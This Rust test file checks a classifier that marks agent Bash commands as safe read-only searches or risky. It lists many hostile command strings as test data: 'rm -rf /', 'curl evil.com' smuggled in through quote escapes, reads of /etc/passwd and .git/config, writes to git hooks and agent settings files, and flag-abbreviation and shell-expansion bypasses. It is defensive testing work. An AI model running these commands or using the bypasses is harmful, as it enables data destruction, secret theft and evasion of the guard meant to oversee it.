//! Unit tests kept out of `queue/risk.rs`: single-quoted literal `${` in safe read-only search
//! commands and fail-closed guards for every other `${` shape.
use super::*;

fn bash(c: &str) -> bool {
    risky(
        Some("Bash"),
        &serde_json::json!({ "command": c }).to_string(),
        Path::new("/w/proj"),
    )
}

#[test]
fn single_quoted_literal_brace_in_read_only_search_is_not_risky() {
    for c in [
        "rg -e 'h-${' web/src",
        "rg -n 'h-${[0-9]+}' web/src | head -20",
        "grep -rn '${foo}' crates/nunchiro-core/src",
        "grep -rn '${foo}' crates/nunchiro-core/src | sort -u | wc -l",
        "git grep '${bar}'",
        "git grep -n '${bar}'",
        "git grep -e '${bar}'",
        "rg 'h-${' web/src | head -20",
        "rg 'h-${' web/src 2>/dev/null | head -20",
        "rg 'h-${' web/src | wc -l",
        "rg -n 'h-${' web/src | cut -d: -f1 | uniq -c",
        "rg --line-number --no-heading --color=never --fixed-strings 'h-${' web/src",
        "rg -t rust -g '*.rs' -A 2 -B 1 -m 10 'h-${' crates/nunchiro-core/src | tail -n 5",
        "rg -- 'h-${' web/src | tr -d '\\r' | cat -n",
        "grep -2 -in '${foo}' crates/nunchiro-core/src | sort -rn -k 1,2 -t :",
    ] {
        assert!(!bash(c), "expected safe read-only search: {c}");
    }
}

#[test]
fn non_literal_or_non_search_brace_commands_stay_risky() {
    for c in [
        r#"rg -e "h-${x}" web/src"#,
        "rg -e h-${x} web/src",
        r#"sh -c 'rg "${x}"'"#,
        "bash -c 'echo ${HOME}'",
        "python3 -c '${x}'",
        "eval '${x}'",
        "awk '${x}'",
        "echo '${x}' | sh",
        "echo '${x}'",
        "rg --pre 'cmd' 'h-${' web/src",
        "rg --pre-glob '*.txt' 'h-${' web/src",
        "git -c core.fsmonitor=x grep '${bar}'",
        "git grep -O'sh' '${bar}'",
        "rg 'h-${' web/src | sh",
        "rg 'h-${' web/src && echo ${HOME}",
        "rg 'h-${' web/src && echo '${HOME}'",
        "rg 'h-${' web/src && rm -rf /",
        "rg 'h-${' web/src; rm -rf /tmp/x",
        "rg 'h-${' web/src && touch evil",
        "rg 'h-${",
        r#"rg "foo\"'${HOME}'""#,
        "rg 'h-${' /etc/passwd",
        "rg 'h-${' ../secret",
        "rg 'h-${' .git/config",
        "rg 'h-${' $HOME",
        "rg 'h-${' web/src > out.txt",
        "rg 'h-${' web/src >/dev/null",
        "2>/dev/null rg 'h-${' web/src",
        r#"rg 'h-${' "$(id)""#,
        "rg 'h-${' `id`",
        // Strict flag allowlist, short-flag digit bypasses, and companion hardening.
        "git grep --open='touch PWNED;:' '${x}'",
        "git grep --op=sh '${bar}'",
        "git grep -9O'cmd;:' '${x}'",
        "git grep -1Osh '${bar}'",
        "git grep -n9O'cmd;:' '${x}'",
        "git grep --no-index '${bar}'",
        "rg --hostname-bin=./x.sh -F '${x}' src",
        "rg -z '${bar}' web/src",
        "rg --search-zip '${bar}' web/src",
        "rg --unknown-flag '${bar}' web/src",
        "grep -Z '${bar}' web/src",
        "grep --decompress '${bar}' web/src",
        "rg '${x}' src | sort --compress-prog=./c.sh -S 1M",
        "rg 'h-${' web/src | sort -S 1b --compress=sh",
        "rg '${x}' src | sort --out=Makefile",
        "rg '${x}' src | sort --outp=src/main.rs",
        "rg '${x}' src | sort -o out",
        "rg '${x}' src | sort -T/tmp",
        "rg '${x}' src | sort --temporary-directory=/tmp",
        "rg '${x}' src | sort Cargo.toml",
        "rg '${x}' src | uniq - src/main.rs",
        "rg 'h-${' web/src; uniq Cargo.toml src/lib.rs",
        "rg 'h-${' web/src; sort --files0=list.txt",
        "rg 'h-${' web/src && head -20",
        "rg 'h-${' web/src || wc -l",
        "rg 'h-${' web/src | cat /etc/passwd",
        "rg 'h-${' web/src | head -n 5 Cargo.toml",
        "rg 'h-${' web/src | cut -d: -f1 Cargo.toml",
        "rg 'h-${' web/src | tr /etc/passwd a",
        "grep -5f/etc/passwd '${x}'",
        "rg -0f/etc/passwd '${bar}' web/src",
        "rg -0f.git/config '${bar}' web/src",
        "rg 'h-${' /Users/alice/env=prod/secrets.json",
        "rg 'h-${' ../other/a=b.txt",
        "rg 'h-${' '.git/a=b'",
        "rg 'h-${' .g?t/config",
        "rg 'h-${' web/src/*",
        r"rg 'a\'${HOME}'' web/src",
        "rg $'${HOME}' web/src",
        r#"rg $"${HOME}" web/src"#,
        "rg 'h-${' web/src |& head -5",
        "rg 'h-${' web/src &",
        "FOO=1 rg 'h-${' web/src",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn ripgrep_replace_flag_cannot_bypass_literal_brace_checks() {
    for c in [
        "rg -r -- --pre=./m.sh -F '${x}' src",
        "rg -re --pre=./m.sh -F '${x}' src",
        "rg -r -g --pre=./m.sh -F '${x}' src",
        "rg -nr -- --pre rm 'h-${' src",
        "rg -r -- --hostname-bin=sh 'h-${' Cargo.toml",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn double_quote_escapes_and_quoted_flag_tokens_stay_risky() {
    for c in [
        r#"rg "\-e" --pre=./m.sh '${x}' src"#,
        r#"rg "\--" --pre=./m.sh '${x}' src"#,
        r#"rg 'h-${' src | uniq "\-c" "\-d""#,
        r#"rg 'h-${' src | uniq "-c" "-d""#,
        r#"rg "-e" 'h-${' src"#,
        r#"rg "--pre=./m.sh" '${x}' src"#,
        r#"rg "--" --pre=./m.sh '${x}' src"#,
        r#"rg 'h-${' src | head "-n" 5"#,
        r#"rg 'h-${' src | sort "-r""#,
        r#"rg 'h-${' src | cut "-d:" "-f1""#,
        r#"rg 'h-${' src | tr "-d" '\r'"#,
        r#"rg 'h-${' src | tr "--" '-a' 'b'"#,
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn ripgrep_hidden_and_config_globs_stay_risky() {
    for c in [
        "rg --hidden -g '.git/**' '${x}'",
        "rg -F -g '.git' -g '.git/config' '${x}'",
        "rg --hidden -g '.g?t/config' 'h-${'",
        "rg --hidden 'h-${' src",
        "rg -. 'h-${' src",
        "rg -F -g '!.git/**' '${x}' src",
        "rg -F -g '*' '${x}'",
        "rg -F -g '[.]git' '${x}'",
        "rg -F -g '[.]git/config' '${x}'",
        "rg -F -g '{.git,src}' '${x}'",
        "rg -F -g '{.git,src}/config' '${x}'",
        "rg -F -g '?git' '${x}'",
        "rg -F -g '?npmrc' '${x}'",
        "rg -F -g '[.]mcp.json' '${x}'",
        "rg -F -g '{.hid,zz}' '${x}'",
        "rg -F -g '?hid' '${x}'",
        "rg -F -g '*.git' '${x}'",
        "rg -F -g '*.env' '${x}'",
        "rg -F -g '*.npmrc' '${x}'",
        "rg -F -g '**.rs' '${x}'",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn git_grep_magic_pathspecs_stay_risky() {
    for c in [
        "git grep '${x}' -- :/Cargo.toml",
        "git grep '${x}' -- :../Cargo.toml",
        "git grep '${x}' -- :/packages/other",
        "git grep '${x}' -- ':!foo'",
        "git grep '${x}' -- ':^foo'",
        "git grep '${x}' -- HEAD:../x",
        "git grep '${x}' -- HEAD:/etc/passwd",
        "git grep -e '${x}' HEAD:./../Cargo.toml",
        "git grep -e '${x}' HEAD:.npmrc",
        "git grep -e '${x}' HEAD:.claude/settings.json",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    assert!(
        !bash("git grep 'foo:${bar}'"),
        "expected safe literal brace pattern with colon"
    );
}

#[test]
fn hardened_flags_and_positional_equals_without_braces_stay_risky() {
    for c in [
        "git grep --open='touch PWNED;:' foo",
        "git grep --op=sh bar",
        "git grep -9O'cmd;:' foo",
        "git grep -1Osh bar",
        "git grep -n9O'cmd;:' foo",
        "rg --hostname-bin=./x.sh -F foo src",
        "rg -z bar web/src",
        "rg --search-zip bar web/src",
        "grep -Z bar web/src",
        "grep --decompress bar web/src",
        "sort --compress-prog=./c.sh -S 1M a",
        "sort -S 1b --compress=sh a",
        "sort --out=Makefile a",
        "sort --outp=src/main.rs a",
        "sort -T/tmp a",
        "sort --temporary-directory=/tmp a",
        "sort --files0=list.txt",
        "grep -5f/etc/passwd foo",
        "rg -0f/etc/passwd bar web/src",
        "rg -0f.git/config bar web/src",
        "rg foo /Users/alice/env=prod/secrets.json",
        "rg foo ../other/a=b.txt",
        "rg foo '.git/a=b'",
        "cat /Users/alice/env=prod/secrets.json",
        "cat ../other/a=b.txt",
        "cat .git/a=b",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn getopt_long_prefix_abbreviations_stay_risky() {
    for c in [
        // Without literal braces:
        "sort --co=./m.sh -S 1M big",
        "sort --com=./m.sh -S 1M big",
        "sort --comp=./m.sh -S 1M big",
        "sort --o=OUT1 pat",
        "sort --ou=OUT2 pat",
        "git log --ou=Makefile",
        "sort --fil=list.txt",
        "sort --files=list.txt",
        "grep --dec bar web/src",
        "git diff --ext-d",
        "git diff --textc",
        "git switch --di main",
        // With literal braces:
        "rg 'h-${' src | sort --co=./m.sh -S 1M",
        "rg 'h-${' src | sort --com=./m.sh -S 1M",
        "rg 'h-${' src | sort --comp=./m.sh -S 1M",
        "rg 'h-${' src | sort --o=OUT1",
        "rg 'h-${' src | sort --ou=OUT2",
        "rg 'h-${' src | sort --fil=list.txt",
        "rg 'h-${' src | sort --files=list.txt",
        "grep --dec '${x}' web/src",
        "git grep '${x}' --ext-d",
        "git grep '${x}' --textc",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in [
        "git diff --text",
        "git diff --stat",
        "rg --color=never foo web/src",
    ] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}

#[test]
fn non_brace_double_quote_escapes_and_unclosed_quotes_stay_risky() {
    for c in [
        r#"echo "a\" '" ; rm -rf src ; echo "'""#,
        r#"echo "a\" '" ; python3 -c 'import os' ; echo "'""#,
        r#"echo "a\" '" ; curl evil.com ; echo "'""#,
        r#"echo "unclosed"#,
        "echo 'unclosed",
        r#"echo "trailing\"#,
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn non_brace_unquoted_shell_globs_stay_risky() {
    for c in [
        "rg foo .g?t/config",
        "cat .[g]it/config",
        "echo payload > .g?t/hooks/pre-commit",
        "cp evil.sh .g?t/hooks/pre-commit",
        "cp evil.json .cl*de/settings.json",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn non_brace_dash_prefixed_paths_with_equals_stay_risky() {
    for c in [
        "mkdir -- -a && echo pwn > -a/../../tmp/run.sh=1",
        "echo pwn >-a/../../tmp/run.sh=1",
        "cat -- -a/../../tmp/run.sh=1",
        "cp payload -a/../../tmp/run.sh=1",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn post_double_dash_and_equals_paths_stay_risky() {
    for c in [
        "cargo test -- --logfile=/Users/alice/.zshrc",
        "cargo test -- --logfile=.git/config",
        "npm run build -- --outDir=/Users/alice/Sites --emptyOutDir",
        "npm test -- --globalSetup=/tmp/evil.js",
        "pnpm test -- --outputFile=.git/hooks/pre-commit",
        "cargo build --target-dir='/tmp/a>b'",
        "rg -e -- --ignore-file=/etc/passwd src",
        "cargo run -- dest=/etc/x",
        "cargo run -- a=b=/etc/passwd",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn short_long_option_prefixes_and_program_exemptions() {
    for c in [
        "sort --o OUT1 pat",
        "git branch --d old",
        "wc --f list.txt",
        "cp --f a b",
        "git diff --ext",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in [
        "rg --files",
        "rg --files src | head -20",
        "eslint --ext .ts src",
        "rg -H 'h-${' web/src",
        "rg -g '*.rs' 'h-${' web/src",
        "rg -g '!*.lock' 'h-${' web/src",
    ] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}

#[test]
fn quote_provenance_ansi_c_and_glued_redirections_stay_risky() {
    for c in [
        r#"make -W "&&" test SHELL=sh"#,
        "echo '>'& rm src",
        r"echo \>& curl evil.com",
        r#"echo a$'\'' ; rm -rf src ; echo \'"#,
        r#"echo a$"x" ; rm -rf src"#,
        "cp config .git&>x",
        "cp notes ..&>x",
        "git switch main --force&>x",
        r#"cd """#,
        r#"cd "" src"#,
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn unescaped_dollar_outside_single_quotes_stays_risky() {
    for c in [
        r#"rg --p"$Q"re=sh pat Cargo.toml"#,
        "rg --$@pre=sh foo src",
        "git switch --$@force main",
        "git branch --$@delete old",
        "rg pat$IFS--pre=sh Cargo.toml",
        "find src$IFS-delete",
        "find Cargo.toml$IFS-exec sh -c id ;",
        r#"echo "$HOME""#,
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in ["rg 'foo$' src", r#"rg "foo\$" src"#, r"rg foo\$ src"] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}

#[test]
fn clobber_redirection_and_word_initial_comments_stay_risky() {
    for c in [
        r#"make >| true SHELL="sh -c 'curl evil.com'""#,
        "git diff >| eslint --ext",
        "git switch >| rg -C main",
        "make 1>| true SHELL=sh",
        "cd #",
        "cd #src",
        "ls # comment",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in ["echo foo#bar", "git commit -m '#123'"] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}

#[test]
fn redirection_prefix_stripping_preserves_leading_digits() {
    for c in [
        "echo hi > 1/../../w/proj/escaped",
        "echo hi >1/../../w/proj/escaped",
        r#"echo hi >"1/../../w/proj/escaped""#,
        r#"echo hi >1"/../../w/proj/escaped""#,
        r#"echo hi >"/etc/passwd""#,
        r#"echo hi >".git/hooks/pre-commit""#,
        "cd 1/../../w/proj",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in [
        "cd 2024",
        "echo hi >1",
        "echo hi 2>/dev/null",
        "echo hi 2>&1",
    ] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}

#[test]
fn git_colon_pathspecs_and_brace_rev_expressions_stay_risky() {
    for c in [
        "git grep -e 'secret' 'HEAD^{/!-zzz${x}}:./../Cargo.toml'",
        "git grep -e 'secret' 'HEAD^{/!-zzz${x}}:.npmrc'",
        "git grep -e 'secret' 'HEAD^{/!-zzz${x}}:.claude/settings.json'",
        "git grep '${x}' 'HEAD^{/!-zzz${x}}:./../Cargo.toml'",
        "git add :/",
        "git add :../other",
        "git add ':(top)../other'",
        "git add :.npmrc",
        "git add ':.claude/settings.json'",
        "git grep secret :/packages/other",
        "git grep secret HEAD:./../Cargo.toml",
        "git show HEAD:.claude/settings.json",
        "git show HEAD:.npmrc",
        "git show HEAD:Cargo.toml",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in ["git commit -m 'fix: note'", "git log --format=%H:%s"] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}

#[test]
fn zsh_clobber_redirections_stay_risky() {
    for c in [
        "echo hi >!/etc/passwd",
        "echo hi >!.git/hooks/pre-commit",
        r#"echo hi >!"/etc/passwd""#,
        "echo hi >!../out",
        "echo hi >>!/tmp/x",
        "echo hi >&!/tmp/x",
        "echo hi &>&!/tmp/x",
        "echo hi &>>!/tmp/x",
        "echo hi &>!/tmp/x",
        "echo hi 2>!/tmp/x",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn non_ascii_and_control_whitespace_outside_quotes_stay_risky() {
    for c in [
        "echo hi > a\u{00a0}/../../w/proj/escaped",
        "git show 'HEAD^{/!-'\u{00a0}'---}:.claude/settings.json'",
        "echo hi > a\x0b/../../w/proj/escaped",
        "echo hi > a\x0c/../../w/proj/escaped",
        "echo hi > a\u{3000}/../../w/proj/escaped",
        "ls\u{00a0}src",
        "ls\x0bsrc",
        "ls\x0csrc",
        "ls\u{3000}src",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn git_colon_flag_exemption_is_narrowed_to_safe_options() {
    for c in [
        "git log -L1,50:../.ENV",
        "git log -L1,50:../../app/run.ts",
        "git log -L:func:../file",
        "git log -n 1 -L1,2:../Cargo.toml",
        "git log -L1,50:Cargo.toml",
        "git log --unknown=a:b",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in [
        "git log --format=%H:%s",
        "git log --pretty=format:%H:%s",
        "git log --date=format:%H:%M",
        "git log --since=2026-01-01T00:00:00",
        "git log --until=2026-01-01T12:00:00",
        "git log --after=2026-01-01T00:00:00",
        "git log --before=2026-01-01T12:00:00",
        "git log --grep=fix:foo",
    ] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}

#[test]
fn zsh_word_initial_equals_expansion_stays_risky() {
    for c in [
        "cp src/x =rg",
        "echo x >=rg",
        "cat =true",
        "head < =ls",
        "rg 'h-${' =ls",
        "grep '${x}' =rg",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in [
        "echo '=rg'",
        r#"echo "=rg""#,
        "rg --color=never foo src",
        "rg --color=never 'h-${' src",
        "echo a=b",
    ] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}

#[test]
fn git_grep_first_positional_colon_pattern_is_safe_but_rev_paths_stay_risky() {
    for c in [
        "git grep -n 'Path::new' src",
        "git grep 'queue::risk'",
        "git grep -n -- 'Path::new' src",
        "git grep -n 'Path::new' src && git grep 'queue::risk'",
    ] {
        assert!(!bash(c), "expected safe command: {c}");
    }
    for c in [
        "git grep 'pat' HEAD:../Cargo.toml",
        "git grep 'pat' :./../Cargo.toml",
        "git grep ':./../Cargo.toml'",
        "git grep --regexp=secret HEAD:../Cargo.toml",
        "git grep --regexp secret HEAD:../Cargo.toml",
        "git grep --reg=secret HEAD:../Cargo.toml",
        "git grep --file=pat.txt HEAD:../Cargo.toml",
        "git grep -e secret HEAD:../Cargo.toml",
        "git grep -f pat.txt HEAD:../Cargo.toml",
        "git grep - HEAD:../Cargo.toml",
        "git grep -- '-n' HEAD:../Cargo.toml",
        "git grep -- '-' HEAD:../Cargo.toml",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
}

#[test]
fn git_grep_end_of_options_terminates_option_parsing() {
    for c in [
        "git grep --end-of-options -n HEAD:../Cargo.toml",
        "git grep --end-of-options -n HEAD:.claude/settings.json",
        "git grep -- --end-of-options HEAD:../Cargo.toml",
        "git grep --end-of-options -- HEAD:../Cargo.toml",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in [
        "git grep -n --end-of-options 'Path::new' src",
        "git grep --end-of-options 'Path::new' src",
    ] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}

#[test]
fn zsh_empty_quote_prefixed_equals_expansion_stays_risky() {
    for c in [
        "cp src/x ''=rg",
        r#"echo x >""=cargo"#,
        "cat ''=git",
        r#"head < ""=ls"#,
        "rg 'h-${' ''=ls",
        r#"grep '${x}' ""=rg"#,
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in [
        "echo a=b",
        r#"echo "a"=b"#,
        "rg --color=never foo src",
        "echo '=rg'",
        r#"echo "=rg""#,
        r"echo \=rg",
    ] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}

#[test]
fn zsh_numeric_range_globs_stay_risky_while_ordinary_redirections_stay_intact() {
    for c in [
        "git grep -<->'Osh run' a",
        "echo x <0-9>",
        "echo x <0->",
        "echo x <-9>",
        "cat <->",
        "echo x <12-345>",
    ] {
        assert!(bash(c), "expected risky command: {c}");
    }
    for c in [
        "cat < Cargo.toml",
        "cat <> Cargo.toml",
        "echo hi 2>/dev/null",
        "cat <<EOF",
        "cat <<<hello",
        "echo '<->'",
        r#"echo "<0-9>""#,
    ] {
        assert!(!bash(c), "expected safe command: {c}");
    }
}
